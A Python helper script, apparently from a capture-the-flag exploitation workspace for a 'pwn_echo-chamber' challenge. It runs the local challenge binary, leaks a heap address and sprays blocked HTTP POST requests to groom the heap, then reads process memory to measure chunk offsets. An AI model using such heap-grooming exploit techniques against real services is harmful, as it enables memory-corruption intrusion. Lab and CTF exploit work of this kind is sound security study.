#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


remote = load("s52r", ROOT / "solve" / "attempt-codex-52" / "source_self_remote.py")
p9 = remote.p9
s52 = remote.s52


def one(burns: int) -> None:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    proc = subprocess.Popen(
        ["./chal"],
        cwd=handout,
        env={**os.environ, "GLIBC_TUNABLES": p9.TUNABLES},
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        start_new_session=True,
    )
    socks = []
    try:
        p9.wait_server(proc)
        t = remote.Target("127.0.0.1", 9999, False)
        hb, lb = remote.p7_leak_host(t, False, keep_open=False)
        remote.prewarm_hlast(t, p9.PRESPAWN)
        for i in range(burns):
            socks.append(remote.blocked_post_hlast(t, f"/BURN{i}", 0x400, b"Q"))
            time.sleep(0.005)
        old_len = int(os.environ.get("OLD_LEN", "0x1F000"), 0)
        p9.VICTIM_LEN = old_len
        p9.VICTIM_PRIME = old_len - 0x800
        old_source = remote.blocked_post_hlast(t, "/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
        for i in range(7): socks.append(remote.blocked_post_hlast(t, f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
        old_victim = remote.blocked_post_hlast(t, "/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
        for i in range(7): socks.append(remote.blocked_post_hlast(t, f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
        old_trigger = remote.two_header_trigger_hlast(t); socks.append(old_trigger); time.sleep(0.05)
        for i in range(7): socks.append(remote.blocked_post_hlast(t, f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
        time.sleep(0.2)
        maps = s52.p5.parse_maps(proc.pid)
        frames = s52.p5.readn_frames(proc.pid, s52.p5.base_for(maps, "/chal"))
        srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
        victims = [f for f in frames if int(f["length"]) == old_len]
        if not srcs or not victims:
            print(f"burns={burns} missing src/victim")
            return
        saddr = int(srcs[-1]["data"])
        paddr = int(victims[-1]["data"])
        bps = []
        for h in s52.p5.find_bytes(proc.pid, b"BBBBMARK222"):
            mp = s52.p5.mapping_for(maps, h)
            if mp and mp.contains(paddr):
                bps.append(h - 0x22 - paddr)
        print(f"burns={burns} heap={hb:#x} S_off={saddr-hb:#x} P_off={paddr-hb:#x} P-S={paddr-saddr:#x} B-P={bps[:3]}")
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
        if proc.poll() is None:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except ProcessLookupError:
                pass
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                pass


def main() -> int:
    for burns in range(int(os.environ.get("BURN_MAX", "16")) + 1):
        one(burns)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
